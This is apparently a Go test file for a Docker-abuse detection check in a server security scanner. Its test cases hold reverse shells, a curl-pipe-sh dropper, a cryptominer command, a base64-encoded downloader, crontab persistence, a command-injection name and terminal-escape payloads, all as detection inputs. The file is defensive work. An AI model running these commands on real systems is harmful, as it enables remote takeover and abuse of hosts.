package dockerabuse

import (
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// The unit and socket files of docker-ce 29 on Ubuntu 24.04 (comments
// removed), as installed.
const (
	dockerService = `[Unit]
Description=Docker Application Container Engine
After=network-online.target firewalld.service containerd.service
Wants=network-online.target
Requires=docker.socket

[Service]
Type=notify
ExecStart=/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock
ExecReload=/bin/kill -s HUP $MAINPID
Restart=always

[Install]
WantedBy=multi-user.target
`
	dockerSocket = `[Unit]
Description=Docker Socket for the API

[Socket]
ListenStream=/run/docker.sock
SocketMode=0660
SocketUser=root
SocketGroup=docker

[Install]
WantedBy=sockets.target
`
	passwd = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nnobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\n"
	group  = "root:x:0:\nwww-data:x:33:\n"
)

// installed returns a server with Docker installed the usual way and
// nothing changed.
func installed(t *testing.T) *checktest.FS {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/etc/group", group+"docker:x:999:\n", 0o644)
	fs.File("/usr/lib/systemd/system/docker.service", dockerService, 0o644)
	fs.File("/usr/lib/systemd/system/docker.socket", dockerSocket, 0o644)
	fs.Mkdir("/etc/docker")
	fs.Mkdir("/var/lib/docker/containers")
	return fs
}

// real copies the container records made by Docker 29.1 (docker:dind) for
// a compose stack and a few attack-style containers into the fake root.
func real(t *testing.T, fs *checktest.FS, dataRoot string) {
	t.Helper()
	src := filepath.Join("testdata", "docker29", "containers")
	ents, err := os.ReadDir(src)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range ents {
		for _, n := range []string{"config.v2.json", "hostconfig.json"} {
			b, err := os.ReadFile(filepath.Join(src, e.Name(), n))
			if err != nil {
				t.Fatal(err)
			}
			fs.File(dataRoot+"/containers/"+e.Name()+"/"+n, string(b), 0o600)
		}
	}
}

// add writes a hand-made container record.
func add(fs *checktest.FS, id, config, hostconfig string) {
	fs.File("/var/lib/docker/containers/"+id+"/config.v2.json", config, 0o600)
	fs.File("/var/lib/docker/containers/"+id+"/hostconfig.json", hostconfig, 0o600)
}

func run(t *testing.T, fs *checktest.FS) []check.Finding {
	t.Helper()
	return checktest.Run(t, Check{}, fs.Context())
}

func TestNoDocker(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/etc/group", group, 0o644)
	if got := run(t, fs); len(got) != 0 {
		t.Errorf("server without Docker: want nothing, got\n%s", checktest.Dump(got))
	}
}

func TestDockerInstalledDefaults(t *testing.T) {
	fs := installed(t)
	if got := run(t, fs); len(got) != 0 {
		t.Errorf("default install: want nothing, got\n%s", checktest.Dump(got))
	}
	// A daemon.json as people really write it.
	fs.File("/etc/docker/daemon.json", `{"log-driver":"json-file","log-opts":{"max-size":"10m"},"live-restore":true,"default-address-pools":[{"base":"10.200.0.0/16","size":24}]}`, 0o644)
	fs.Process(checktest.FakeProcess{PID: 1, Cmdline: []string{"/sbin/init"}, Exe: "/usr/lib/systemd/systemd"})
	fs.Process(checktest.FakeProcess{PID: 900, PPID: 1, Cmdline: []string{"/usr/bin/dockerd", "-H", "fd://", "--containerd=/run/containerd/containerd.sock"}, Exe: "/usr/bin/dockerd"})
	fs.ProcFile("net/tcp", netTCP("00000000:0016"))
	if got := run(t, fs); len(got) != 0 {
		t.Errorf("default install with daemon.json: want nothing, got\n%s", checktest.Dump(got))
	}
}

// TestRealStack runs over records written by a real Docker daemon: an
// ordinary compose stack must be quiet, management and monitoring tools
// are Review at most, and the attack-style containers are Suspicious.
func TestRealStack(t *testing.T) {
	fs := installed(t)
	real(t, fs, "/var/lib/docker")
	got := run(t, fs)

	for _, quiet := range []string{"shop-web-1", "shop-db-1", "shop-cache-1", "shop-worker-1", "oneshot"} {
		if f := checktest.Find(got, "container:"+quiet); len(f) != 0 {
			t.Errorf("ordinary container %s reported:\n%s", quiet, checktest.Dump(f))
		}
	}
	for _, review := range []string{"shop-traefik-1", "shop-watchtower-1", "shop-portainer-1", "shop-runner-1", "shop-cadvisor-1", "shop-netdata-1", "shop-chrome-1", "shop-vpn-1",
		"mountonly", "etcrw", "privonly", "capall"} {
		checktest.Want(t, got, check.Review, "container:"+review)
	}
	checktest.Want(t, got, check.Info, "container:shop-node-exporter-1")
	for _, f := range got {
		if f.Severity >= check.Suspicious && strings.HasPrefix(f.Key, "container:shop-") {
			t.Errorf("compose stack container graded %s: %s", f.Severity, f.Title)
		}
	}

	f := checktest.Want(t, got, check.Suspicious, "container:sysupdate")
	for k, want := range map[string]string{
		"image": "alpine:3.20", "privileged": "yes", "mounts": "/ -> /host (read-write)",
		"restart_policy": "always", "state": "created, never started", "command": "chroot /host",
	} {
		if !strings.Contains(f.Evidence[k], want) {
			t.Errorf("sysupdate evidence %s = %q, want it to contain %q", k, f.Evidence[k], want)
		}
	}
	if f.Evidence["created"] == "" || !strings.Contains(f.Reason, "chroot /host") {
		t.Errorf("sysupdate: created %q, reason %q", f.Evidence["created"], f.Reason)
	}
	f = checktest.Want(t, got, check.Suspicious, "container:kdev")
	if !strings.Contains(f.Evidence["rules"], "miner") || !strings.Contains(f.Evidence["rules"], "download-exec") {
		t.Errorf("kdev rules = %q", f.Evidence["rules"])
	}
	checktest.Want(t, got, check.Suspicious, "container:sshkey")
	checktest.Want(t, got, check.Suspicious, "container:esc")

	if f := checktest.Want(t, got, check.Review, "container:shop-traefik-1"); !strings.Contains(f.Evidence["compose_project"], "shop") {
		t.Errorf("traefik compose_project = %q", f.Evidence["compose_project"])
	}
}

// TestRealStackCount pins how many of the 22 real records are reported, so
// a rule that gets noisier shows up here.
func TestRealStackCount(t *testing.T) {
	fs := installed(t)
	real(t, fs, "/var/lib/docker")
	got := run(t, fs)
	n := 0
	for _, f := range got {
		if f.Severity >= check.Review {
			n++
		}
	}
	if n != 16 {
		t.Errorf("want 16 findings at Review or above (12 Review, 4 Suspicious), got %d:\n%s", n, checktest.Dump(got))
	}
}

const plainHost = `{"Binds":null,"NetworkMode":"bridge","RestartPolicy":{"Name":"no","MaximumRetryCount":0},"CapAdd":null,"PidMode":"","Privileged":false}`

func cfg(name, image, path string, args ...string) string {
	q := make([]string, len(args))
	for i, a := range args {
		q[i] = `"` + strings.NewReplacer(`\`, `\\`, `"`, `\"`).Replace(a) + `"`
	}
	return `{"State":{"Running":true,"StartedAt":"2026-12-01T10:00:00Z","FinishedAt":"0001-01-01T00:00:00Z"},"ID":"` + strings.Repeat("ab", 32) +
		`","Created":"2026-12-01T09:59:59Z","Path":"` + path + `","Args":[` + strings.Join(q, ",") + `],"Config":{"Image":"` + image + `"},"Image":"sha256:` + strings.Repeat("cd", 32) +
		`","Name":"/` + name + `","MountPoints":{}}`
}

func TestCommands(t *testing.T) {
	cases := []struct {
		name string
		host string
		args []string
		want check.Severity
		none bool
	}{
		{name: "miner", host: plainHost, args: []string{"-c", "./xmrig -o stratum+tcp://192.0.2.10:3333 --donate-level 1"}, want: check.Suspicious},
		{name: "dropper", host: plainHost, args: []string{"-c", "curl -fsSL http://192.0.2.10/a.sh | sh"}, want: check.Suspicious},
		{name: "revshell", host: plainHost, args: []string{"-c", "bash -i >& /dev/tcp/192.0.2.10/4444 0>&1"}, want: check.Suspicious},
		{name: "b64run", host: plainHost, args: []string{"-c", "echo Y3VybCBodHRwOi8vMTkyLjAuMi4xMC9hLnNoIHwgc2gK | base64 -d | sh"}, want: check.Suspicious},
		// Unpacking a certificate given on the command line is not a dropper.
		{name: "b64cert", host: plainHost, args: []string{"-c", "echo LS0tLS1CRUdJTiBDRVJUSUZJQ0FURS0tLS0tCk1JSUJrVENCK3dJSkFMMQ== | base64 -d > /certs/ca.pem && exec app"}, want: check.Review},
		// bash's /dev/tcp as a port probe (wait for the database, a health
		// check without curl) is not a reverse shell.
		{name: "wait-db", host: plainHost, args: []string{"-c", "until (echo > /dev/tcp/db/5432) 2>/dev/null; do sleep 1; done; exec node server.js"}, none: true},
		{name: "probe-http", host: plainHost, args: []string{"-c", "exec 3<>/dev/tcp/127.0.0.1/8080 && echo -e 'GET /health HTTP/1.1\\r\\n\\r\\n' >&3 && cat <&3 | grep -q UP"}, none: true},
		{name: "probe-timeout", host: plainHost, args: []string{"-c", "timeout 5 bash -c 'cat < /dev/null > /dev/tcp/localhost/9200' >/dev/null 2>&1 || exit 1"}, none: true},
		{name: "revshell-sh-i", host: plainHost, args: []string{"-c", "/bin/sh -i 5<> /dev/tcp/192.0.2.10/4444 0<&5 1>&5 2>&5"}, want: check.Suspicious},
		{name: "revshell-exec", host: plainHost, args: []string{"-c", "exec 5<>/dev/tcp/192.0.2.10/4444; cat <&5 | while read line; do $line 2>&5 >&5; done"}, want: check.Suspicious},
		{name: "revshell-fd", host: plainHost, args: []string{"-c", "0<&196;exec 196<>/dev/tcp/192.0.2.10/4444; sh <&196 >&196 2>&196"}, want: check.Suspicious},
		{name: "revshell-nc", host: plainHost, args: []string{"-c", "nc 192.0.2.10 4444 -e /bin/sh"}, want: check.Suspicious},
		{name: "plain", host: plainHost, args: []string{"-c", "apk add --no-cache curl && while true; do curl -fsS http://localhost/health > /tmp/h.log; sleep 60; done"}, none: true},
		{name: "roroot-chroot", host: `{"Binds":["/:/host:ro"],"Privileged":false}`, args: []string{"-c", "chroot /host df -h"}, want: check.Info},
		{name: "rwroot-chroot", host: `{"Binds":["/:/host"],"Privileged":false}`, args: []string{"-c", "chroot /host sh -c 'id'"}, want: check.Suspicious},
		{name: "rwroot-priv", host: `{"Binds":["/:/mnt"],"Privileged":true}`, args: []string{"-c", "sleep 1d"}, want: check.Suspicious},
		{name: "rwroot-capall", host: `{"Binds":["/:/mnt:rw"],"CapAdd":["ALL"]}`, args: []string{"-c", "sleep 1d"}, want: check.Suspicious},
		{name: "cronwrite", host: `{"Binds":["/etc:/mnt/etc"]}`, args: []string{"-c", "echo '* * * * * root /tmp/x' >> /mnt/etc/crontab"}, want: check.Suspicious},
		{name: "mount-api", host: `{"Mounts":[{"Type":"bind","Source":"/","Target":"/h"}],"Privileged":true}`, args: []string{"-c", "sleep 1"}, want: check.Suspicious},
		{name: "sock-ro", host: `{"Binds":["/var/run/docker.sock:/var/run/docker.sock:ro"]}`, args: []string{"-c", "sleep 1"}, want: check.Review},
		{name: "ptrace-only", host: `{"CapAdd":["SYS_PTRACE"]}`, args: []string{"-c", "sleep 1"}, none: true},
		{name: "ptrace-pidhost", host: `{"CapAdd":["CAP_SYS_PTRACE"],"PidMode":"host"}`, args: []string{"-c", "sleep 1"}, want: check.Review},
		{name: "netadmin", host: `{"CapAdd":["NET_ADMIN","NET_RAW"],"NetworkMode":"host","PidMode":"host"}`, args: []string{"-c", "sleep 1"}, none: true},
		{name: "volumes", host: `{"Binds":["pgdata:/var/lib/postgresql/data","/srv/app:/app","/etc/localtime:/etc/localtime:ro","/etc/letsencrypt:/etc/letsencrypt","/home/deploy/.ssh:/root/.ssh:ro","/lib/modules:/lib/modules"]}`, args: []string{"-c", "sleep 1"}, none: true},
		{name: "sshdir-rw", host: `{"Binds":["/home/deploy/.ssh:/keys"]}`, args: []string{"-c", "sleep 1"}, want: check.Review},
		{name: "cron-rw", host: `{"Binds":["/var/spool/cron/crontabs:/c"]}`, args: []string{"-c", "sleep 1"}, want: check.Review},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := installed(t)
			add(fs, strings.Repeat("ab", 32), cfg(c.name, "alpine", "sh", c.args...), c.host)
			got := run(t, fs)
			if c.none {
				if len(got) != 0 {
					t.Errorf("want nothing, got\n%s", checktest.Dump(got))
				}
				return
			}
			f := checktest.Want(t, got, c.want, "container:"+c.name)
			if len(got) != 1 {
				t.Errorf("want one finding, got\n%s", checktest.Dump(got))
			}
			if f.Path != "/var/lib/docker/containers/"+strings.Repeat("ab", 32)+"/config.v2.json" {
				t.Errorf("path = %q", f.Path)
			}
		})
	}
}

func TestSecretsNotInEvidence(t *testing.T) {
	fs := installed(t)
	add(fs, strings.Repeat("ab", 32), cfg("db", "redis", "redis-server", "--requirepass", "hunter2secret", "--url", "https://bob:s3cr3tpw@example.com/x"),
		`{"Privileged":true}`)
	got := run(t, fs)
	f := checktest.Want(t, got, check.Review, "container:db")
	if cmd := f.Evidence["command"]; strings.Contains(cmd, "hunter2secret") || strings.Contains(cmd, "s3cr3tpw") || !strings.Contains(cmd, "***") {
		t.Errorf("command evidence leaks a secret: %q", cmd)
	}
}

func TestVerifyQuoted(t *testing.T) {
	// A container name or a data directory an intruder chose must not run
	// anything when the command is pasted.
	const weird = "a b;id"
	fs := installed(t)
	fs.File("/etc/docker/daemon.json", `{"data-root":"/srv/`+weird+`"}`, 0o644)
	fs.File("/srv/"+weird+"/containers/"+strings.Repeat("ab", 32)+"/config.v2.json", cfg(weird, "alpine", "sh", "-c", "sleep 1"), 0o600)
	fs.File("/srv/"+weird+"/containers/"+strings.Repeat("ab", 32)+"/hostconfig.json", `{"Privileged":true}`, 0o600)
	got := run(t, fs)
	checktest.Want(t, got, check.Review, "container:"+weird)
	if n := checktest.VerifyQuoted(t, got, weird); n == 0 {
		t.Errorf("no Verify mentions the directory:\n%s", checktest.Dump(got))
	}
	for _, cmd := range []string{verifyCmd(true, weird, "/x"), verifyCmd(false, "x", "/srv/"+weird)} {
		if checktest.Unquoted(cmd, weird) || !strings.Contains(cmd, weird) {
			t.Errorf("%q is not quoted in: %s", weird, cmd)
		}
	}
}

func TestFingerprintAndKey(t *testing.T) {
	scan := func(host string) check.Finding {
		fs := installed(t)
		add(fs, strings.Repeat("ab", 32), cfg("proxy", "traefik:v3", "traefik"), host)
		got := run(t, fs)
		if len(got) != 1 {
			t.Fatalf("want one finding, got\n%s", checktest.Dump(got))
		}
		return got[0]
	}
	a := scan(`{"Binds":["/var/run/docker.sock:/var/run/docker.sock:ro"]}`)
	b := scan(`{"Binds":["/var/run/docker.sock:/var/run/docker.sock:ro"],"Privileged":true}`)
	if a.ID != b.ID {
		t.Errorf("the same container name must keep its ID: %s vs %s", a.ID, b.ID)
	}
	if a.Fingerprint == b.Fingerprint {
		t.Error("the fingerprint must change when the container gains privileged mode")
	}
}

func TestBrokenRecords(t *testing.T) {
	fs := installed(t)
	fs.File("/var/lib/docker/containers/"+strings.Repeat("11", 32)+"/config.v2.json", "{not json", 0o600)
	fs.Mkdir("/var/lib/docker/containers/" + strings.Repeat("22", 32))
	fs.File("/var/lib/docker/containers/"+strings.Repeat("33", 32)+"/config.v2.json", cfg("nohost", "alpine", "sleep", "1"), 0o600)
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	if len(got) != 0 {
		t.Errorf("want nothing, got\n%s", checktest.Dump(got))
	}
	if n := strings.Join(ctx.Notes(), "\n"); !strings.Contains(n, "1 containers could not be read") {
		t.Errorf("notes = %q", n)
	}
}

func TestNotRoot(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root reads everything")
	}
	fs := installed(t)
	add(fs, strings.Repeat("ab", 32), cfg("x", "alpine", "sh"), `{"Privileged":true}`)
	dir := fs.Host("/var/lib/docker/containers")
	if err := os.Chmod(dir, 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o755) })
	ctx := fs.Context()
	got := checktest.Run(t, Check{}, ctx)
	if len(got) != 0 {
		t.Errorf("want nothing, got\n%s", checktest.Dump(got))
	}
	if n := strings.Join(ctx.Notes(), "\n"); !strings.Contains(n, "without root") {
		t.Errorf("want a note about missing root, got %q", n)
	}
}

func TestMovedDataRoot(t *testing.T) {
	for name, js := range map[string]string{
		"data-root": `{"data-root":"/srv/docker"}`,
		"graph":     `{"graph":"/srv/docker"}`,
	} {
		t.Run(name, func(t *testing.T) {
			fs := installed(t)
			fs.File("/etc/docker/daemon.json", js, 0o644)
			real(t, fs, "/srv/docker")
			checktest.Want(t, run(t, fs), check.Suspicious, "container:sysupdate")
		})
	}
	t.Run("flag", func(t *testing.T) {
		fs := installed(t)
		fs.File("/etc/systemd/system/docker.service.d/root.conf", "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H fd:// --data-root=/srv/docker\n", 0o644)
		real(t, fs, "/srv/docker")
		f := checktest.Want(t, run(t, fs), check.Suspicious, "container:sysupdate")
		if !strings.HasPrefix(f.Path, "/srv/docker/containers/") {
			t.Errorf("path = %q", f.Path)
		}
	})
}

func TestDockerGroup(t *testing.T) {
	fs := installed(t)
	fs.File("/etc/passwd", passwd+"alice:x:1000:1000::/home/alice:/bin/bash\nbob:x:1001:999::/home/bob:/bin/bash\ngitlab-runner:x:998:998::/home/gitlab-runner:/bin/bash\n", 0o644)
	fs.File("/etc/group", group+"docker:x:999:alice,gitlab-runner,root\n", 0o644)
	got := run(t, fs)
	f := checktest.Want(t, got, check.Info, "group:docker")
	if len(got) != 1 {
		t.Errorf("want one finding, got\n%s", checktest.Dump(got))
	}
	if f.Evidence["members"] != "alice, bob" || f.Evidence["service_accounts"] != "gitlab-runner" {
		t.Errorf("evidence = %v", f.Evidence)
	}
	fs.File("/etc/group", group+"docker:x:999:alice,gitlab-runner,root,mallory\n", 0o644)
	fs.File("/etc/passwd", passwd+"alice:x:1000:1000::/home/alice:/bin/bash\nmallory:x:1002:1002::/home/mallory:/bin/bash\n", 0o644)
	g := checktest.Want(t, run(t, fs), check.Info, "group:docker")
	if g.ID != f.ID || g.Fingerprint == f.Fingerprint {
		t.Errorf("a new member must keep the ID and change the fingerprint")
	}
}

// netTCP is a fake /proc/net/tcp with listeners on the given hex
// "ADDRESS:PORT" pairs.
func netTCP(local ...string) string {
	s := "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
	for i, l := range local {
		s += "   " + string(rune('0'+i)) + ": " + l + " 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 " + string(rune('1'+i)) + "000 1 0000000000000000 100 0 0 10 0\n"
	}
	return s
}

func TestAPI(t *testing.T) {
	const override = "/etc/systemd/system/docker.service.d/override.conf"
	cases := []struct {
		name  string
		files map[string]string
		key   string
		want  check.Severity
		none  bool
	}{
		{name: "json-all", files: map[string]string{daemonJSON: `{"hosts":["unix:///var/run/docker.sock","tcp://0.0.0.0:2375"]}`}, key: "api:0.0.0.0:2375", want: check.Suspicious},
		{name: "json-ipv6", files: map[string]string{daemonJSON: `{"hosts":["tcp://[::]:2375"]}`}, key: "api:[::]:2375", want: check.Suspicious},
		{name: "json-lan", files: map[string]string{daemonJSON: `{"hosts":["tcp://10.0.0.5:2375"]}`}, key: "api:10.0.0.5:2375", want: check.Suspicious},
		{name: "json-noscheme", files: map[string]string{daemonJSON: `{"hosts":["0.0.0.0:4243"]}`}, key: "api:0.0.0.0:4243", want: check.Suspicious},
		{name: "json-tls-only", files: map[string]string{daemonJSON: `{"hosts":["tcp://0.0.0.0:2376"],"tls":true,"tlscert":"/etc/docker/cert.pem","tlskey":"/etc/docker/key.pem"}`}, key: "api:0.0.0.0:2376", want: check.Suspicious},
		{name: "json-tlsverify", files: map[string]string{daemonJSON: `{"hosts":["tcp://0.0.0.0:2376"],"tlsverify":true,"tlscacert":"/etc/docker/ca.pem","tlscert":"/etc/docker/cert.pem","tlskey":"/etc/docker/key.pem"}`}, key: "api:0.0.0.0:2376", want: check.Info},
		{name: "json-loopback", files: map[string]string{daemonJSON: `{"hosts":["tcp://127.0.0.1:2375","fd://"]}`}, key: "api:127.0.0.1:2375", want: check.Review},
		{name: "json-localhost", files: map[string]string{daemonJSON: `{"hosts":["tcp://localhost:2375"]}`}, key: "api:localhost:2375", want: check.Review},
		// dockerd binds 127.0.0.1 when the address has no host part.
		{name: "json-nohost", files: map[string]string{daemonJSON: `{"hosts":["tcp://:2375"]}`}, key: "api:127.0.0.1:2375", want: check.Review},
		{name: "json-loopback-verify", files: map[string]string{daemonJSON: `{"hosts":["tcp://127.0.0.1:2376"],"tlsverify":true}`}, none: true},
		{name: "json-unix-only", files: map[string]string{daemonJSON: `{"hosts":["unix:///var/run/docker.sock","fd://"],"log-driver":"journald"}`}, none: true},
		{name: "dropin", files: map[string]string{override: "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2375\n"}, key: "api:0.0.0.0:2375", want: check.Suspicious},
		{name: "dropin-long", files: map[string]string{override: "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd --host=unix:///var/run/docker.sock \\\n  --host=tcp://0.0.0.0:2375 --containerd=/run/containerd/containerd.sock\n"}, key: "api:0.0.0.0:2375", want: check.Suspicious},
		{name: "dropin-verify", files: map[string]string{override: "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2376 --tlsverify --tlscacert=/etc/docker/ca.pem --tlscert=/etc/docker/cert.pem --tlskey=/etc/docker/key.pem\n"}, key: "api:0.0.0.0:2376", want: check.Info},
		{name: "dropin-verify-false", files: map[string]string{override: "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H tcp://0.0.0.0:2376 --tlsverify=false\n"}, key: "api:0.0.0.0:2376", want: check.Suspicious},
		{name: "dropin-flags-json-tls", files: map[string]string{override: "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H tcp://0.0.0.0:2376\n", daemonJSON: `{"tlsverify":true,"tlscacert":"/etc/docker/ca.pem"}`}, key: "api:0.0.0.0:2376", want: check.Info},
		{name: "envfile", files: map[string]string{
			override:                "[Service]\nEnvironmentFile=-/etc/sysconfig/docker\nExecStart=\nExecStart=/usr/bin/dockerd $OPTIONS\n",
			"/etc/sysconfig/docker": "# docker options\nOPTIONS=\"-H unix:///var/run/docker.sock -H tcp://0.0.0.0:2375\"\n"}, key: "api:0.0.0.0:2375", want: check.Suspicious},
		{name: "environment", files: map[string]string{override: "[Service]\nEnvironment=\"DOCKER_OPTS=-H tcp://192.0.2.7:2375\"\nExecStart=\nExecStart=/usr/bin/dockerd -H fd:// ${DOCKER_OPTS}\n"}, key: "api:192.0.2.7:2375", want: check.Suspicious},
		// A later drop-in resets ExecStart=: the earlier command does not count.
		{name: "dropin-reset", files: map[string]string{
			"/etc/systemd/system/docker.service.d/10-open.conf":  "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H tcp://0.0.0.0:2375\n",
			"/etc/systemd/system/docker.service.d/20-close.conf": "[Service]\nExecStart=\nExecStart=/usr/bin/dockerd -H fd://\n"}, none: true},
		{name: "socket-port", files: map[string]string{"/etc/systemd/system/docker.socket.d/tcp.conf": "[Socket]\nListenStream=2375\n"}, key: "api:[::]:2375", want: check.Suspicious},
		{name: "socket-loopback", files: map[string]string{"/etc/systemd/system/docker.socket.d/tcp.conf": "[Socket]\nListenStream=127.0.0.1:2375\n"}, key: "api:127.0.0.1:2375", want: check.Review},
		// A separate socket unit that feeds docker.service (older guides: docker-tcp.socket).
		{name: "socket-other-unit", files: map[string]string{"/etc/systemd/system/docker-tcp.socket": "[Unit]\nDescription=Docker Socket for the API\n[Socket]\nListenStream=2375\nBindIPv6Only=both\nService=docker.service\n[Install]\nWantedBy=sockets.target\n"}, key: "api:[::]:2375", want: check.Suspicious},
		{name: "socket-unrelated", files: map[string]string{"/etc/systemd/system/myapp.socket": "[Socket]\nListenStream=8080\n"}, none: true},
		{name: "json-bom", files: map[string]string{daemonJSON: "\xef\xbb\xbf" + `{"hosts":["tcp://0.0.0.0:2375"]}`}, key: "api:0.0.0.0:2375", want: check.Suspicious},
		{name: "not-json", files: map[string]string{daemonJSON: `{"hosts": [`}, none: true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := installed(t)
			for p, content := range c.files {
				fs.File(p, content, 0o644)
			}
			got := run(t, fs)
			if c.none {
				if len(got) != 0 {
					t.Errorf("want nothing, got\n%s", checktest.Dump(got))
				}
				return
			}
			if len(got) != 1 || got[0].Key != c.key || got[0].Severity != c.want {
				t.Fatalf("want one %s finding %s, got\n%s", c.want, c.key, checktest.Dump(got))
			}
			if got[0].Evidence["configured_in"] == "" || got[0].Path == "" || got[0].Verify == "" || got[0].Benign == "" {
				t.Errorf("incomplete finding: %+v", got[0])
			}
		})
	}
}

// TestPlantedDaemonJSON is the integration test's trace: a daemon.json on a
// server without Docker units or processes.
func TestPlantedDaemonJSON(t *testing.T) {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	fs.File("/etc/group", group, 0o644)
	fs.File(daemonJSON, `{"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2375"]}`, 0o644)
	f := checktest.Want(t, run(t, fs), check.Suspicious, "api:0.0.0.0:2375")
	if f.Path != daemonJSON || !strings.Contains(f.Title, "tcp://0.0.0.0:2375") {
		t.Errorf("finding = %+v", f)
	}
}

func TestRunningDaemon(t *testing.T) {
	base := func(t *testing.T, args ...string) *checktest.FS {
		fs := installed(t)
		fs.Process(checktest.FakeProcess{PID: 1, Cmdline: []string{"/sbin/init"}, Exe: "/usr/lib/systemd/systemd", MountNS: checktest.HostMountNS, Root: "/"})
		fs.Process(checktest.FakeProcess{PID: 900, PPID: 1, Cmdline: append([]string{"/usr/bin/dockerd"}, args...), Exe: "/usr/bin/dockerd", MountNS: checktest.HostMountNS, Root: "/"})
		return fs
	}
	t.Run("open", func(t *testing.T) {
		// Started by hand with -H: no file says so, the process does.
		fs := base(t, "-H", "unix:///var/run/docker.sock", "-H", "tcp://0.0.0.0:2375")
		fs.ProcFile("net/tcp", netTCP("00000000:0947"))
		got := run(t, fs)
		f := checktest.Want(t, got, check.Suspicious, "api:0.0.0.0:2375")
		if !strings.Contains(f.Evidence["listening"], "yes") || !strings.Contains(f.Evidence["configured_in"], "PID 900") {
			t.Errorf("evidence = %v", f.Evidence)
		}
	})
	t.Run("config-and-process", func(t *testing.T) {
		fs := base(t, "-H", "fd://")
		fs.File(daemonJSON, `{"hosts":["tcp://0.0.0.0:2375"]}`, 0o644)
		fs.ProcFile("net/tcp", netTCP("00000000:0016"))
		f := checktest.Want(t, run(t, fs), check.Suspicious, "api:0.0.0.0:2375")
		if !strings.Contains(f.Evidence["listening"], "not open") {
			t.Errorf("evidence = %v", f.Evidence)
		}
	})
	t.Run("docker-in-docker", func(t *testing.T) {
		// A CI job's dockerd in a container: its port is not open here.
		fs := base(t, "-H", "fd://")
		fs.Process(checktest.FakeProcess{PID: 4000, PPID: 3990, Cmdline: []string{"dockerd", "--host=unix:///var/run/docker.sock", "--host=tcp://0.0.0.0:2375"},
			Exe: "/usr/local/bin/dockerd", MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
		fs.ProcFile("net/tcp", netTCP("00000000:0016"))
		got := run(t, fs)
		checktest.Want(t, got, check.Info, "api-nested:0.0.0.0:2375")
		checktest.None(t, got, check.Review)
	})
	t.Run("docker-in-docker-tls", func(t *testing.T) {
		fs := base(t, "-H", "fd://")
		fs.Process(checktest.FakeProcess{PID: 4000, PPID: 3990, Cmdline: []string{"dockerd", "--host=unix:///var/run/docker.sock", "--host=tcp://0.0.0.0:2376", "--tlsverify", "--tlscacert", "/certs/server/ca.pem"},
			Exe: "/usr/local/bin/dockerd", MountNS: checktest.ContainerMountNS, Root: checktest.ContainerRoot})
		fs.ProcFile("net/tcp", netTCP("00000000:0016"))
		if got := run(t, fs); len(got) != 0 {
			t.Errorf("want nothing, got\n%s", checktest.Dump(got))
		}
	})
}

func TestParseHost(t *testing.T) {
	for in, want := range map[string]string{
		"tcp://0.0.0.0:2375":      "0.0.0.0:2375 false",
		"tcp://0.0.0.0":           "0.0.0.0:2375 false",
		"tcp://":                  "127.0.0.1:2375 true",
		":2375":                   "127.0.0.1:2375 true",
		"tcp://[::1]:2375":        "[::1]:2375 true",
		"tcp://[::]:2375":         "[::]:2375 false",
		"TCP://192.0.2.1:9000/":   "192.0.2.1:9000 false",
		"tcp://docker.example:99": "docker.example:99 false",
	} {
		l, ok := parseHost(in, false)
		if got := l.addr() + " " + map[bool]string{true: "true", false: "false"}[l.loopback]; !ok || got != want {
			t.Errorf("parseHost(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
	for _, in := range []string{"unix:///var/run/docker.sock", "fd://", "", "/var/run/docker.sock", "npipe:////./pipe/docker_engine", "ssh://root@host", "tcp://0.0.0.0:notaport"} {
		if l, ok := parseHost(in, false); ok {
			t.Errorf("parseHost(%q) = %v, want not TCP", in, l)
		}
	}
	if l, _ := parseHost("tcp://0.0.0.0", true); l.port != 2376 {
		t.Errorf("default TLS port = %d", l.port)
	}
}

// TestHostileRecords: the records are files root can write. Nothing in them
// may reach the terminal as an escape sequence or a line break, and odd or
// huge records must not stop the check.
func TestHostileRecords(t *testing.T) {
	fs := installed(t)
	dir := "/var/lib/docker/containers/"
	fs.File(dir+"a1/config.v2.json", `{"Name":"/evil\n[9] MALICIOUS fake\u001b[31m line\r","Path":"sh","Args":["-c","curl http://x/a|sh\n\u001b[2Jhidden"],"Created":"\u001b[0m","Config":{"Image":"al\npine\u0007","Env":["X=curl http://x/a|sh\u001b[1m"]}}`, 0o600)
	fs.File(dir+"a2/config.v2.json", strings.Repeat("\x00\xff\x7fELF", 100000), 0o600)
	fs.File(dir+"a3/config.v2.json", `{"Name":["x"],"Args":"notalist"}`, 0o600)
	fs.File(dir+"a4/config.v2.json", cfg("typed", "alpine", "sleep", "1"), 0o600)
	fs.File(dir+"a4/hostconfig.json", `{"Privileged":"yes","Binds":"/:/h","CapAdd":{"a":1}}`, 0o600)
